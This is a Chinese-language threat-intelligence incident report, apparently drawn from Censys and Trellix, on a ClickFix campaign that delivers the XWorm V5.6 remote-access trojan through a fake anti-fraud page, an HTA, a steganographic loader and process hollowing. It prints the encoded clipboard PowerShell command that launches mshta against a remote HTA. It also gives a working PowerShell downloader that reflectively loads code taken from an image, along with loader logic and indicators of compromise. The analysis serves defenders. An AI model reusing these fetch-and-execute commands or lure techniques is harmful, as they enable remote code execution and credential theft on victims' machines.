# [事件] XWorm木马借ClickFix反欺诈验证页面诱导执行恶意命令

* **攻击类型**：ClickFix 剪贴板命令诱导（伪造 `AntiFraud Authenticator` 验证页面 + HTA 提权加载 + 图像隐写与 PhantomVAI 进程镂空）投递 XWorm V5.6 远控木马（附同期 `.lnk` 多阶段伪装可执行文件变体）
* **活跃时间与地区**：2025 年 9 月至 2026 年 4 月（Censys 于 2026 年 4 月捕获活跃 ClickFix 页面与载荷，`archive[.]org` 隐写图像条目创建时间为 `20250904`；PhantomVAI Loader 最早于 2025 年 10 月被披露；XWorm 家族自 2022 年起活跃）；利用被入侵的土耳其医疗设备企业网站（`orcanmedikal[.]com[.]tr`），C2 位于英国曼彻斯特（M247 / AS9009），PhantomVAI/XWorm 整体波及全球政府、医疗、科技与制造业目标（Censys 全网 HTTP 响应体指纹狩猎在 42 条高置信结果中命中 6 个同源实例，均部署于 `orcanmedikal[.]com[.]tr` 及其子域，返回完全一致的 1,655 字节响应体）
* **涉事软件与样本**：
  * **伪装载体与页面**：伪造 `AntiFraud Authenticator` 安全验证页（部署于 `orcanmedikal[.]com[.]tr`、`www.orcanmedikal[.]com[.]tr`、`mail.orcanmedikal[.]com[.]tr`，页面响应体 SHA-256：`c52314cea0d81acd337cec2f968e55d20c52aca4504d7c452842cd1dcfb9fdf1`）；Trellix 同期监测变体伪装为 `Discord.exe` 及系统文件名 `System32.exe` / `Xclient.exe`
  * **恶意家族与加载器**：PhantomVAI Loader（.NET MaaS 加载器，又名 VMDetectLoader / VMDetector Loader，伪装为 `Microsoft.Win32.TaskScheduler.dll`）、XWorm V5.6（内部名称 `SecondDirect.exe`）
  * **下载域名、URL 与 C2**：
    * ClickFix HTA：`hxxps://orcanmedikal[.]com[.]tr/tool[.]hta`
    * 隐写图像托管：`hxxps://archive[.]org/download/optimized_msi_20250904/optimized_MSI[.]png`
    * 载荷暂存域名与 URL：`4a-m[.]al`（`hxxps://4a-m[.]al/ConvertedFile[.]txt`）
    * XWorm V5.6 C2：`86.106.85[.]194:9000`（英国曼彻斯特 AS9009，自签名 TLS 证书 `CN=WIN-3O8L0TLB135`，指纹 `b67d8db2f53547b4a5b070b736cd93cbdf3ece21109972d54f193e8ede0b584b`；互斥体 `UGUHrsQaOFvrEntr`；通信密钥 `<123456789>`；活动标识 `XWorm V5.6`；USB 传播文件名 `USB.exe`；键盘记录路径 `\Log.tmp`）
    * Trellix 同期变体下载服务端：`hxxp://85[.]203[.]4[.]232:5000/Discord.exe`（互斥体 `1JJyHGXN8Jb9yEZG`，计划任务名 `XClient`）
  * **样本哈希**：
    * `tool.hta`（110 KB）：SHA-256 `020668f00325631bec2b9c6dd8596d7744e118f68424fdbb28eb2a318f3a7adf` / MD5 `6eecd66ae05253ef93d83ece6b821d8b`
    * 隐写 JPEG（`stage2_optimized_MSI.jpg`，2.9 MB，3840×2160）：SHA-256 `656991f4dabe0e5d989be730dac86a2cf294b6b538b08d7db7a0a72f0c6c484b`
    * PhantomVAI Loader DLL（`stage3_phantomvai_loader.dll`，1.1 MB PE32 .NET）：SHA-256 `adc2f550e7ff2b707a070ffaa50fc367af6a01c037f1f5b347c444cca3c9a650` / MD5 `34e90568af4dcd40f4f04174ec326e2a`
    * 反转编码载荷（`ConvertedFile.txt`）：SHA-256 `6f67c7441e31d448502050c9783a1032c307946323f29e41a82fb19915c59531` / MD5 `e013048d6ae5bb1289e36c9742b58934`
    * XWorm V5.6 载荷（`SecondDirect.exe`，36,864 字节 PE32 .NET）：SHA-256 `7e13561d794f7065e9cb3afc319acc7ac9861b4cf653082c1a11d5cc25a5d1f1` / MD5 `46912c7ccc19ec28668f1e2771c37eed`
    * Trellix 同期多阶段变体 MD5：恶意 `.lnk` 文件 `c2f66498298c1af28da64eb5392a4a6e`、`Discord.exe` `4e98e45377fbf1390676ca36dbef0b85`、`main.exe` `cb3241ff094bb1292dc7841148a7431e`、`main.dll` `7c1129af104acf9cc4c0793077e9c5df`、`System32.exe` `72eb8c4ffd6d5f721ed3ee121264b53f`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（侵入合法站点部署假验证页）

* **行为序列与强迫交互**：
  1. 攻击者入侵土耳其医疗设备企业合法网站 `orcanmedikal[.]com[.]tr`，在其主域名、`www` 及 `mail` 等全部子域共 6 个 Web 服务实例上部署完全相同的 1,655 字节静态诱骗页面，页面标题伪装为「AntiFraud Authenticator」（反欺诈身份验证器）。
  2. Censys 分析指出，该落地页本身未在页面内直接给出在运行框粘贴命令的完整操作步骤，结合前置钓鱼邮件等投递环节向受害者下发执行引导，引导用户访问该页面点击大号蓝色「COPY」按钮以获取“反欺诈个人验证代码”。
  3. 当用户点击「COPY」按钮（部分 ClickFix 变体在页面加载时即自动写入）后，网页前端脚本调用 `navigator.clipboard.writeText()` 将一段 Base64 编码的 PowerShell 命令静默写入系统剪贴板，并在页面中触发系统提示交互。
* **真实诱骗原话 / 界面文案**：

> **【网页标题与验证引导弹窗文案】**
> * `"AntiFraud Authenticator"`（反欺诈身份验证器）
> * `"Please click COPY to get your AntiFraud Personal Authenticator code."`（请点击 COPY 获取您的反欺诈个人验证器代码。）
> * `"COPY"`（按钮文案：复制）

#### 阶段 2：诱导执行与 HTA 提权加载

* **行为序列与强迫交互**：
  1. 受害者在系统运行框（`Win + R`）或终端中粘贴并执行剪贴板中的命令：
     `powershell -EncodedCommand UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgAG0AcwBoAHQAYQAuAGUAeABlACAAaAB0AHQAcABzADoALwAvAG8AcgBjAGEAbgBtAGUAZABpAGsAYQBsAC4AYwBvAG0ALgB0AHIALwB0AG8AbwBsAC4AaAB0AGEAIAAtAFYAZQByAGIAIABSAHUAbgBBAHMA`
  2. 上述 UTF-16LE Base64 解码为：`Start-Process mshta.exe hxxps://orcanmedikal[.]com[.]tr/tool[.]hta -Verb RunAs`。该命令借助 Windows 合法签名组件 `mshta.exe` 远程拉取并执行 `tool.hta`，同时通过 `-Verb RunAs` 参数向受害者请求管理员权限（UAC 提权）。
  3. `tool.hta`（110 KB）以隐藏任务栏和最小化窗口方式运行（`SHOWINTASKBAR="no"`、`WINDOWSTATE="minimize"`），内含立即执行函数（IIFE），在去掉两组交错插入的 Unicode 表情/生僻字符分隔符并忽略约 600 行仅用于文件膨胀的诱饵 AES-JS 库后，拼装出 `WScript.Shell.Run(cmd, 0, false)`，以静默无窗口模式启动第 3 阶段 PowerShell 下载器。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段除 UAC 系统框外的额外文字话术。

![阶段 2 实景（报告原图）：tool.hta 文件内含 Unicode 表情与多语种字符分隔符的混淆脚本片段](../assets/report_screenshots/p4_cf/censys-com-a75d2b190f_86205da0.png)

#### 阶段 3：图像隐写加载器提取与内存反射执行

* **行为序列与强迫交互**：
  1. 隐蔽执行的 PowerShell 脚本（655 字节）通过 `Net.WebClient` 从合法开源档案馆 `archive[.]org` 下载一张 2.9 MB、3840×2160 分辨率的 JPEG 图像（`optimized_MSI[.]png`）。
  2. 脚本利用正则匹配提取图像数据尾部（自字节偏移 `1,390,750` 至 `2,900,137`）隐藏在 `BaseStart-` 与 `-BaseEnd` 标记之间的 1,509,376 字节 Base64 字符串，在内存中直接解码为 1.1 MB 的 PE32 .NET 程序集（PhantomVAI Loader，内部伪装名为 `Microsoft.Win32.TaskScheduler.dll`）。
  3. 脚本通过 `[Reflection.Assembly]::Load()` 反射加载该 DLL，并调用 `ClassLibrary1.Home.VAI` 方法，传入经过字符串反转及 Base64 编码的暂存地址 `$olinia`（`0hHduUGbpZEZlRnclZnbvN0LsFmLt1SY08yL6MHc0RHa` 解码还原为 `hxxps://4a-m[.]al/ConvertedFile[.]txt`）以及目标注入进程名 `RegAsm`、持久化参数 `startup_onstart` 等配置。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：虚拟机检测、进程镂空与 XWorm V5.6 远控收割（含 `.lnk` 变体行为对照）

* **行为序列与强迫交互**：
  1. **PhantomVAI Loader 注入链（Censys 样本）**：
     * Loader 通过 WMI 与设备枚举检测是否处于 VirtualBox、VMware 或 VirtualPC 虚拟机环境；若确认不在沙箱中，则从 `hxxps://4a-m[.]al/ConvertedFile[.]txt` 下载载荷文本。
     * 将下载内容执行字符串反转并 Base64 解码，在内存中还原出 36,864 字节的 XWorm V5.6 主体 PE 文件（`SecondDirect.exe`），随后调用 `Mandark.Load()`（`CreateProcess` 挂起创建、`ZwUnmapViewOfSection`、`VirtualAllocEx`、`WriteProcessMemory`、`SetThreadContext`、`ResumeThread`）将其进程镂空注入至合法 .NET 工具 `RegAsm.exe` 中运行，并通过计划任务与启动项注册表建立持久化。
     * XWorm V5.6 解密 `Settings` 类中的 AES-256-ECB 密文后连回 C2 `86.106.85[.]194:9000`，向攻击者提供键盘记录（`\Log.tmp`）、摄像头捕获、屏幕截图、凭证窃取、USB 蠕虫传播（`USB.exe`）及远程 Shell 控制权限。
  2. **Trellix 同期演进变体对照（`.lnk` 伪装可执行文件链）**：
     * 在 Trellix 同步追踪的 XWorm 演进链条中，攻击者通过钓鱼邮件投递恶意 `.lnk` 快捷方式文件，在 `\Temp\` 目录写入 `payload.txt`（内容为 `"domethelegandary-ontop hackingtest f**ked"`）并从 `hxxp://85[.]203[.]4[.]232:5000/Discord.exe` 下载带有合法 Discord 图标的 `.NET` 木马 `Discord.exe`。
     * `Discord.exe` 释放并启动 `main.exe` 与仿冒系统文件的 `system32.exe`：`main.exe` 释放 Nuitka 编译的 `main.dll`（导出 `run_code` 并含 2 个 TLS 回调），并通过写注册表 `HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\WindowsFirewall\DisableFirewall` 永久关闭 Windows 防火墙；`system32.exe` 在检测虚拟机（命中则调用 `.failfast` 自终止）后，自我复制为 `Xclient.exe`，通过 PowerShell `Add-MpPreference -ExclusionPath / -ExclusionProcess` 添加 Defender 白名单，创建每分钟运行一次的计划任务 `XClient` 及注册表自启项 `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\XClient`，解密 C2 后执行远程下载、文件窃密、系统关机/重启及 DDoS 攻击等后门指令。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的对话话术（仅在样本内部伪造 `Discord.exe`、`system32.exe` 及 `Microsoft.Win32.TaskScheduler.dll` 等文件/图标名称以混淆用户与管理员视线）。

---

### 真实样本静态逆向与代码对抗特征

* **阶段 1 剪贴板写入的编码命令与解码结果**：
  ```powershell
  powershell -EncodedCommand UwB0AGEAcgB0AC0AUAByAG8AYwBlAHMAcwAgAG0AcwBoAHQAYQAuAGUAeABlACAAaAB0AHQAcABzADoALwAvAG8AcgBjAGEAbgBtAGUAZABpAGsAYQBsAC4AYwBvAG0ALgB0AHIALwB0AG8AbwBsAC4AaAB0AGEAIAAtAFYAZQByAGIAIABSAHUAbgBBAHMA
  # UTF-16LE 解码明文:
  Start-Process mshta.exe https://orcanmedikal.com.tr/tool.hta -Verb RunAs
  ```
* **阶段 2 `tool.hta` Unicode 分隔符混淆与诱饵膨胀**：
  * HTA 内使用两组截然不同的 Unicode 分隔符逐字符穿插混淆：Base64 载荷块使用 `🕷ᾭ🖐ᤴ🧸ᬋᏍ֖ྎ🦷ࡐ⶜ൕ⠞ĕ`，PowerShell 命令结构片段使用 `ᬤ⪏аǳᮙ೐⡾ᐦᗏẸަࣆଜ্┫`。
  * 由 `passman()` 函数通过正则剥离分隔符并用自然英语词汇命名混淆变量（如 `huggers` 对应 `WScript.Shell`、`deciduousness` 对应 Base64 载荷、`napaceous` 对应 PowerShell 命令），并内嵌约 600 行无实际调用的 AES-JS（CTR 模式）库，将 2 KB 有效逻辑膨胀至 110 KB 以干扰静态复杂度检测。
* **阶段 3 隐写提取与反射加载代码（655 字节 PowerShell）**：
  ```powershell
  $wc = New-Object Net.WebClient; $wc.Encoding = [System.Text.Encoding]::UTF8;
  $null = ($wc.DownloadString('https://archive.org/download/optimized_msi_20250904/optimized_MSI.png')
    -match 'BaseStart-(.*?)-BaseEnd');
  $valor = $matches[1];
  $assembly = [Reflection.Assembly]::Load([Convert]::FromBase64String($valor));
  $type = $assembly.GetType('ClassLibrary1.Home');
  $method = $type.GetMethod('VAI');
  $method.Invoke($null, [object[]]@($olinia,'0','C:\Users\Public\Downloads','Name_File',
    'RegAsm','','RegAsm','0','URL','C:\Users\Public\Downloads','Name_File',
    'hta','1','0','Task_Name','0','startup_onstart'));
  ```
* **阶段 4 PhantomVAI Loader 状态机（Babel 混淆，135,953 行 C#）**：
  * 方法 `XJfVwkZyFI`（即混淆后的 `VAI`）通过 45 个 `switch` 分支控制流平坦化调度：
  ```csharp
  Case 32: s = Strings.StrReverse(P_0);             // 反转 $olinia 参数
  Case 31: bytes = Convert.FromBase64String(s);     // 解码为 URL 字节
  Case  6: address = UTF8.GetString(bytes);         // 获取 hxxps://4a-m[.]al/ConvertedFile[.]txt
  Case 29: text2 = webClient.DownloadString(addr);  // 下载载荷文本
  Case  2: text2 = Strings.StrReverse(text2);       // 反转载荷文本
  Case 21: array = Convert.FromBase64String(text2); // 若非纯十六进制则 Base64 解码出 PE 二进制
  Case  5: Mandark.Load(array, text3, args);        // RUNPE 进程镂空注入 RegAsm.exe
  ```
* **阶段 5 XWorm V5.6 配置类与互斥体派生 AES-256-ECB 密钥逻辑**：
  ```csharp
  public class Settings {
      public static string Hosts = "FBMIAqlOmrXJo7A2Dp7Xkw==";
      public static string Port = "029Oa4pSn/Y3eiyvoRZ5Sg==";
      public static string KEY = "IyUibtRDndwYUGDdeHGhhw==";
      public static string Mutex = "UGUHrsQaOFvrEntr";
  }
  // AlgorithmAES.Decrypt() 密钥派生：32 字节密钥存在 1 字节重叠（索引 15）
  MD5CryptoServiceProvider md5 = new MD5CryptoServiceProvider();
  byte[] key = new byte[32];
  byte[] hash = md5.ComputeHash(Encoding.UTF8.GetBytes(Settings.Mutex));
  Array.Copy(hash, 0, key, 0, 16);   // MD5 -> [0:16]
  Array.Copy(hash, 0, key, 15, 16);  // MD5 -> [15:31]
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Censys: Technique-Based Approach Hunting Web-Delivered Malware](https://censys.com/blog/technique-based-approach-hunting-web-delivered-malware)
  * [Trellix: XWorm's Evolving Infection Chain](https://www.trellix.com/blogs/research/xworms-evolving-infection-chain-from-predictable-to-deceptive)
